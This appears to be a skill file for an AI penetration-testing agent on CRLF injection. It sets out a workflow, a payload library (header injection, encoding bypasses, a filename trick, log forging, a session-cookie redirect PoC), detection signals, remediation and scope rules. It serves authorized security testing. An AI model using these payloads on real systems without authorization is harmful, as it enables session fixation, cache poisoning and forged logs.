---
skill: crlf-injection
name: CRLF Injection Testing
version: 1.0.0
category: injection
severity: medium-high
owasp: [A03:2021]
cwe: [CWE-93, CWE-113]
tags: [vapt, injection, crlf, header, encoding]
inputs: [target, endpoints, parameter]
outputs: [findings.json, poc/, evidence/]
---

# CRLF Injection

## Purpose
Detect carriage-return / line-feed injection where user input reaches an HTTP
header, log line, or file name without sanitisation, allowing an attacker to
add or modify headers and (with response splitting) craft arbitrary responses.

## When to Use
- Parameters reflected into `Location`, `Set-Cookie`, `Content-Disposition`,
  custom headers.
- Redirect endpoints (`?next=`, `?url=`, `?return=`).
- File-download endpoints setting `Content-Disposition: filename=<input>`.
- Log-viewing endpoints / log injection.
- Any endpoint where `\r` or `\n` reaches a header builder.

## Preconditions & Signals
- User input appears in a response header value.
- Redirect endpoint with controllable target.
- Cookie set from a query parameter.
- Download filename derived from input.

## Agent Workflow
1. **Identify reflection** — find params appearing in headers.
2. **Baseline** — record response headers.
3. **LF probe** — inject `%0a`; look for a new header or header shift.
4. **CRLF probe** — inject `%0d%0aX-Injected:1`; check response.
5. **Encoding bypass** — try double-encode, unicode, overlong, mixed case.
6. **Header injection PoC** — inject `Set-Cookie`, `Content-Type`, `Location`.
7. **Escalate to response splitting** — see `06-http-response-splitting.md`.
8. **Evidence** — raw request/response with injected header.

## Payload Library

**Core CRLF sequences**
```
%0d%0a
%0a
%0d
%0d%0a%0d%0a
\r\n
\r\n\r\n
```

**Header injection**
```
%0d%0aX-Injected:%201
%0d%0aSet-Cookie:%20pwned=1
%0d%0aContent-Type:%20text/html
%0d%0aLocation:%20https://evil.example
```

**Encoding bypasses**
```
%250d%250a            # double URL-encode
%25250d%25250a        # triple
%E5%98%8A%E5%98%8D    # UTF-8 overlong for CR LF
%c0%8d%c0%8a          # overlong
%0d%0A                # case variant
%0D%0A
%u000d%u000a          # IIS/unicode
```

**Filename / Content-Disposition**
```
file.txt%0d%0aContent-Length:%200
file.txt"; filename="evil.exe
```

**Log injection (log forging)**
```
admin%0d%0a2024-01-01 00:00:00 INFO login success user=admin
```

**Combined PoC (header injection into redirect)**
```
GET /redirect?url=https://good.example%0d%0aSet-Cookie:%20session=attacker HTTP/1.1
Host: target.example
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| New `X-Injected` header in response | CRLF injection confirmed |
| `Set-Cookie` added | Confirmed, exploitable |
| `Location` changed | Confirmed |
| Log line forged (visible in log viewer) | Log injection confirmed |
| Response body split | Escalate to response splitting |

## False Positives
- Server normalises/escapes `\r\n` before header write.
- WAF strips payload.
- Reflection is in body only, not headers.

## Tooling
`curl --path-as-is`, `Burp Suite` (Repeater), `crlfuzz`, `nuclei -t crlf`,
custom Python fuzzer, `interactsh` for blind cases.

## Reporting
Endpoint, parameter, payload, injected header evidence, impact
(cookie fixation, XSS via response splitting, cache poisoning, log forging).

## Remediation
- Strip `\r`, `\n`, `%0d`, `%0a` from any value written to headers.
- Use framework APIs that encode header values.
- Validate redirect targets against an allowlist.
- Sanitise filenames in `Content-Disposition`.
- Encode log entries.

## Safety & Rules
- Authorized scope only.
- Use a harmless injected header (`X-Injected: 1`) for proof.
- Do not hijack real user sessions; use test accounts.
- Avoid poisoning shared caches; use disposable paths.

## References
- OWASP: "CRLF Injection"
- CWE-93 / CWE-113
- PortSwigger: "CRLF injection"